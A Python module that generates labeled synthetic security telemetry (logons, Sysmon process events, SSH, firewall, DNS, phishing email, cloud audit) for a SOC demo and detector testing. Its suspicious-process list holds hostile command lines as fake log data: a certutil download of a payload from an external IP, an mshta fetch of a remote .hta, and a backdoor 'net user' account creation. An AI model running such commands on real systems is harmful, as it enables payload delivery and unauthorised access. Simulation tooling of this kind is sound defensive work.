"""SOC simulation environment.

Generates reproducible synthetic security telemetry for demonstration and
testing without any paid cloud services or real security telemetry.

All generated events carry `simulated=True` and are clearly labeled as synthetic.
"""

import random
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone
from enum import Enum
from typing import Any, Dict, List, Optional

DEFAULT_START_TIME = datetime(2026, 12, 19, 0, 0, 0, tzinfo=timezone.utc)

DEFAULT_START_TIME = datetime(2026, 12, 19, 0, 0, 0, tzinfo=timezone.utc)


class SimulationScenario(str, Enum):
    MIXED = "mixed"
    NORMAL = "normal"
    MALWARE = "malware"
    BRUTEFORCE = "bruteforce"
    PHISHING = "phishing"
    PRIVILEGE_CHANGE = "privilege_change"
    NETWORK_ANOMALY = "network_anomaly"


# --- Deterministic synthetic data pools ---

HOSTNAMES = [
    "WS-DEV-001", "WS-DEV-002", "WS-MKT-005", "WS-SALES-010",
    "SRV-WEB-01", "SRV-WEB-02", "SRV-DB-01", "SRV-MAIL-01",
    "SRV-DC-01", "LAPTOP-EXEC-03", "WS-ENG-14", "SRV-FILE-01",
]
USERS = [
    "jdoe", "asmith", "rjohnson", "mlee", "sgarcia", "dowen",
    "pcarter", "kmartin", "ljackson", "admin", "svc_backup",
    "svc_sql", "lhodges", "tward",
]
IPS_INTERNAL = [
    "10.0.1.10", "10.0.1.15", "10.0.1.20", "10.0.1.25", "10.0.1.30",
    "10.0.1.35", "10.0.1.40", "10.0.1.45", "10.0.1.50", "10.0.1.55",
]
IPS_EXTERNAL = [
    "198.51.100.23", "203.0.113.47", "192.0.2.88", "185.220.101.41",
    "45.142.121.9", "91.218.234.11", "216.239.32.21", "142.250.190.46",
]
DOMAINS = [
    "microsoft.com", "office.com", "windowsupdate.com",
    "login.live.com", "account.microsoft.com",
    "suspicious-login.net", "malware-c2.example", "phishing-alert.com",
    "update-fake.com", "secure-bank-verify.com",
]
PROCESSES_NORMAL = [
    ("explorer.exe", "C:\\Windows\\explorer.exe"),
    ("chrome.exe", "C:\\Program Files\\Google\\Chrome\\chrome.exe"),
    ("outlook.exe", "C:\\Program Files\\Microsoft Office\\outlook.exe"),
    ("svchost.exe", "C:\\Windows\\System32\\svchost.exe"),
    ("lsass.exe", "C:\\Windows\\System32\\lsass.exe"),
    ("powershell.exe", "C:\\Windows\\System32\\WindowsPowerShell\\powershell.exe"),
    ("cmd.exe", "C:\\Windows\\System32\\cmd.exe"),
]
PROCESSES_SUSPICIOUS = [
    ("powershell.exe", "C:\\Windows\\SysWOW64\\WindowsPowerShell\\powershell.exe -enc JAB..."),
    ("cmd.exe", "C:\\Windows\\Temp\\x.cmd /c net user hacker P@ssw0rd /add"),
    ("rundll32.exe", "C:\\Windows\\Temp\\malicious.dll,DllRegisterServer"),
    ("certutil.exe", "C:\\Windows\\System32\\certutil.exe -urlcache -f http://198.51.100.23/payload.exe C:\\Users\\Public\\payload.exe"),
    ("mshta.exe", "C:\\Windows\\System32\\mshta.exe http://suspicious-login.net/payload.hta"),
]
MITRE_MAP = {
    "powershell_encoded": "T1059.001",
    "net_user_add": "T1136.001",
    "rundll32_dll": "T1218.011",
    "certutil_download": "T1105",
    "mshta_hta": "T1218.001",
    "bruteforce_ssh": "T1110.001",
    "bruteforce_rdp": "T1110.001",
    "phishing_email": "T1566.001",
    "token_manipulation": "T1134.001",
    "privilege_escalation": "T1548.001",
    "lateral_wmi": "T1047",
}


@dataclass
class SimulationConfig:
    seed: int = 42
    events_per_minute: int = 60
    duration_minutes: int = 60
    scenario: SimulationScenario = SimulationScenario.MIXED
    start_time: Optional[str] = None


@dataclass
class SimulationResult:
    config: SimulationConfig
    events_generated: int
    events: List[Dict[str, Any]]
    scenario: str
    generated_at: str


class EventGenerator:
    """Deterministic synthetic security-event generator."""

    def __init__(self, seed: int = 42):
        self.seed = seed
        self.rng = random.Random(seed)
        self._seq = 0

    def _pick(self, seq):
        return self.rng.choice(seq)

    def _weighted_pick(self, seq, weights):
        return self.rng.choices(seq, weights=weights, k=1)[0]

    def _ip(self, external: bool = False) -> str:
        return self._pick(IPS_EXTERNAL if external else IPS_INTERNAL)

    def _time_offset(self, minutes: int) -> datetime:
        base = datetime.now(timezone.utc) - timedelta(minutes=minutes)
        return base + timedelta(seconds=self.rng.randint(0, minutes * 60))

    def _event(self, event_time: datetime, source: str, category: str,
               severity: str, severity_score: int, data: dict,
               simulated: bool = True, asset_hostname: Optional[str] = None) -> dict:
        self._seq += 1
        return {
            "event_id": f"sim-{self.seed}-{self._seq}",
            "event_time": event_time.isoformat(),
            "source": source,
            "category": category,
            "severity": severity,
            "severity_score": severity_score,
            "source_connector": "simulation",
            "data": data,
            "raw_reference": f"simulation://{source}/{self.seed}-{self._seq}",
            "simulated": simulated,
            "asset_hostname": asset_hostname,
        }

    # ------------------------------------------------------------------
    # Telemetry generators
    # ------------------------------------------------------------------

    def windows_security_event(self, t: datetime, suspicious: bool = False) -> dict:
        if suspicious:
            data = {
                "event_id": 4625,
                "account_name": self._pick(USERS),
                "source_address": self._ip(external=True),
                "source_port": self.rng.randint(1024, 65535),
                "workstation": self._pick(HOSTNAMES),
                "failure_reason": "Password did not match",
                "logon_type": 3,
            }
            return self._event(
                t, "windows", "authentication", "medium", 6, data,
                asset_hostname=self._pick(HOSTNAMES))
        data = {
            "event_id": 4624,
            "account_name": self._pick(USERS),
            "source_address": self._ip(),
            "logon_type": 2,
            "workstation": self._pick(HOSTNAMES),
        }
        return self._event(
            t, "windows", "authentication", "info", 1, data,
            asset_hostname=self._pick(HOSTNAMES))

    def sysmon_process_event(self, t: datetime, suspicious: bool = False) -> dict:
        if suspicious:
            proc, cmd = self._pick(PROCESSES_SUSPICIOUS)
            mitre = self._pick(list(MITRE_MAP.values()))
            data = {
                "event_id": 1,
                "process_name": proc,
                "process_path": cmd.split(" ")[0],
                "command_line": cmd,
                "pid": self.rng.randint(1000, 99999),
                "parent_process": "explorer.exe",
                "user": self._pick(USERS),
                "hash_sha256": "".join(self.rng.choice("0123456789abcdef") for _ in range(64)),
                "mitre_technique": mitre,
            }
            severity = self._weighted_pick(["high", "critical"], [7, 3])
            score = 8 if severity == "high" else 10
            return self._event(
                t, "sysmon", "process", severity, score, data,
                asset_hostname=self._pick(HOSTNAMES))
        proc, path = self._pick(PROCESSES_NORMAL)
        data = {
            "event_id": 1,
            "process_name": proc,
            "process_path": path,
            "command_line": path,
            "pid": self.rng.randint(1000, 99999),
            "parent_process": "services.exe",
            "user": self._pick(USERS),
        }
        return self._event(
            t, "sysmon", "process", "info", 1, data,
            asset_hostname=self._pick(HOSTNAMES))

    def linux_auth_log(self, t: datetime, suspicious: bool = False) -> dict:
        user = self._pick(USERS)
        src = self._ip(external=True) if suspicious else self._ip()
        data = {
            "facility": "auth",
            "priority": "notice" if not suspicious else "warning",
            "message": f"sshd[{self.rng.randint(1000,9999)}]: "
                       f"{'Failed password' if suspicious else 'Accepted password'} "
                       f"for {user} from {src} port {self.rng.randint(1024,65535)} ssh2",
            "source_address": src,
            "account_name": user,
        }
        sev = "medium" if suspicious else "info"
        score = 5 if suspicious else 1
        return self._event(
            t, "linux_auth", "authentication", sev, score, data,
            asset_hostname=self._pick(HOSTNAMES))

    def firewall_event(self, t: datetime, suspicious: bool = False) -> dict:
        action = "DENY" if suspicious else "ACCEPT"
        data = {
            "action": action,
            "src_ip": self._ip(external=True) if suspicious else self._ip(),
            "dst_ip": self._ip(),
            "src_port": self.rng.randint(1024, 65535),
            "dst_port": self.rng.choice([22, 80, 443, 3389, 445, 1433]),
            "protocol": self._pick(["tcp", "udp"]),
            "interface": "eth0",
        }
        sev = "high" if suspicious and data["dst_port"] in (3389, 445) else "low"
        score = 7 if sev == "high" else 2
        return self._event(
            t, "firewall", "network", sev, score, data,
            asset_hostname=self._pick(HOSTNAMES))

    def dns_event(self, t: datetime, suspicious: bool = False) -> dict:
        domain = self._pick(DOMAINS) if suspicious else self._pick(DOMAINS[:5])
        data = {
            "query": domain,
            "query_type": "A",
            "response_code": "NOERROR",
            "resolver": "10.0.1.1",
            "client_ip": self._ip(),
        }
        sev = "medium" if suspicious else "info"
        score = 5 if suspicious else 1
        return self._event(
            t, "dns", "dns", sev, score, data,
            asset_hostname=self._pick(HOSTNAMES))

    def network_connection(self, t: datetime, suspicious: bool = False) -> dict:
        is_outbound = self.rng.random() < 0.7
        data = {
            "src_ip": self._ip() if not is_outbound else self._ip(),
            "dst_ip": self._ip(external=True) if is_outbound else self._ip(),
            "src_port": self.rng.randint(1024, 65535),
            "dst_port": self.rng.choice([80, 443, 22, 445, 3389, 53]),
            "protocol": "tcp",
            "direction": "outbound" if is_outbound else "inbound",
            "bytes_sent": self.rng.randint(100, 10_000_000),
            "bytes_received": self.rng.randint(100, 10_000_000),
        }
        suspicious_flag = suspicious or data["dst_port"] in (445, 3389) and data["direction"] == "outbound"
        sev = "high" if suspicious_flag else "low"
        score = 7 if suspicious_flag else 2
        return self._event(
            t, "network", "network", sev, score, data,
            asset_hostname=self._pick(HOSTNAMES))

    def email_event(self, t: datetime, suspicious: bool = False) -> dict:
        sender = f"user{self.rng.randint(1,999)}@{self._pick(DOMAINS)}"
        recipient = self._pick(USERS) + "@company.local"
        subject = (
            "Urgent: Verify your account now" if suspicious
            else "Weekly team sync notes"
        )
        data = {
            "sender": sender,
            "recipient": recipient,
            "subject": subject,
            "message_id": f"<sim-{self.seed}-{self._seq}@{sender.split('@')[1]}>",
            "has_attachment": suspicious,
            "attachment_name": "Invoice_2026.pdf.exe" if suspicious else "agenda.pdf",
            "urls": [f"http://{self._pick(DOMAINS)}/verify"] if suspicious else [],
        }
        sev = "high" if suspicious else "info"
        score = 8 if suspicious else 1
        return self._event(
            t, "email", "email", sev, score, data,
            asset_hostname=self._pick(HOSTNAMES))

    def cloud_audit_event(self, t: datetime, suspicious: bool = False) -> dict:
        operation = (
            "Add-AzureADDirectoryRoleMember" if suspicious else "Update-UserProfile"
        )
        data = {
            "tenant": "contoso.onmicrosoft.com",
            "operation": operation,
            "actor": self._pick(USERS),
            "target": self._pick(USERS),
            "source_address": self._ip(external=True) if suspicious else self._ip(),
            "result": "success",
        }
        sev = "high" if suspicious else "info"
        score = 7 if suspicious else 1
        return self._event(
            t, "cloud_audit", "cloud", sev, score, data,
            asset_hostname=self._pick(HOSTNAMES))

    # ------------------------------------------------------------------
    # Scenario generators
    # ------------------------------------------------------------------

    def _scenario_weight(self, scenario: SimulationScenario) -> dict:
        """Return (generator, weight) pairs per scenario."""
        base = [
            (self.windows_security_event, 18),
            (self.sysmon_process_event, 15),
            (self.linux_auth_log, 12),
            (self.firewall_event, 12),
            (self.dns_event, 10),
            (self.network_connection, 12),
            (self.email_event, 10),
            (self.cloud_audit_event, 11),
        ]
        if scenario == SimulationScenario.NORMAL:
            return base
        if scenario == SimulationScenario.MALWARE:
            return [
                (lambda t: self.sysmon_process_event(t, suspicious=True), 30),
                (self.firewall_event, 15),
                (self.network_connection, 20),
                (self.windows_security_event, 15),
                (self.linux_auth_log, 10),
                (self.dns_event, 10),
            ]
        if scenario == SimulationScenario.BRUTEFORCE:
            return [
                (lambda t: self.windows_security_event(t, suspicious=True), 40),
                (lambda t: self.linux_auth_log(t, suspicious=True), 25),
                (self.firewall_event, 15),
                (self.network_connection, 10),
                (self.windows_security_event, 10),
            ]
        if scenario == SimulationScenario.PHISHING:
            return [
                (lambda t: self.email_event(t, suspicious=True), 45),
                (self.dns_event, 20),
                (self.firewall_event, 15),
                (self.windows_security_event, 10),
                (self.cloud_audit_event, 10),
            ]
        if scenario == SimulationScenario.PRIVILEGE_CHANGE:
            return [
                (self.windows_security_event, 25),
                (self.cloud_audit_event, 35),
                (self.sysmon_process_event, 20),
                (self.linux_auth_log, 10),
                (self.firewall_event, 10),
            ]
        if scenario == SimulationScenario.NETWORK_ANOMALY:
            return [
                (lambda t: self.network_connection(t, suspicious=True), 40),
                (lambda t: self.dns_event(t, suspicious=True), 25),
                (self.firewall_event, 20),
                (self.windows_security_event, 10),
                (self.linux_auth_log, 5),
            ]
        # MIXED
        suspicious = self.rng.random() < 0.15
        return [
            (lambda t: gen(t, suspicious=suspicious), w)
            for gen, w in base
        ]

    def generate(self, config: SimulationConfig) -> SimulationResult:
        """Generate a batch of synthetic events per config."""
        self.rng = random.Random(config.seed)
        self._seq = 0
        start = (
            datetime.fromisoformat(config.start_time)
            if config.start_time
            else DEFAULT_START_TIME
        )
        scenario = config.scenario
        events: List[dict] = []
        interval_seconds = max(1, int((config.duration_minutes * 60) / config.events_per_minute))

        gens = self._scenario_weight(scenario)
        generators = [g for g, _ in gens]
        weights = [w for _, w in gens]

        for i in range(config.events_per_minute * config.duration_minutes):
            t = start + timedelta(seconds=i * interval_seconds)
            gen = self._weighted_pick(generators, weights)
            events.append(gen(t))

        self.rng.shuffle(events)
        return SimulationResult(
            config=config,
            events_generated=len(events),
            events=events,
            scenario=scenario.value,
            generated_at=datetime.now(timezone.utc).isoformat(),
        )


class SimulationService:
    """In-memory simulation service (persists generated events in cache for the demo)."""

    def __init__(self):
        self._configs: Dict[str, SimulationConfig] = {}
        self._results: Dict[str, SimulationResult] = {}

    def create_config(self, config: SimulationConfig) -> SimulationConfig:
        self._configs[config.seed] = config
        return config

    def get_config(self, seed: int) -> Optional[SimulationConfig]:
        return self._configs.get(seed)

    def generate(self, config: SimulationConfig) -> SimulationResult:
        gen = EventGenerator(seed=config.seed)
        result = gen.generate(config)
        self._results[config.seed] = result
        return result

    def replay(self, seed: int) -> Optional[SimulationResult]:
        return self._results.get(seed)

    def list_scenarios(self) -> List[dict]:
        return [
            {"value": s.value, "label": s.value.replace("_", " ").title()}
            for s in SimulationScenario
        ]


simulation_service = SimulationService()
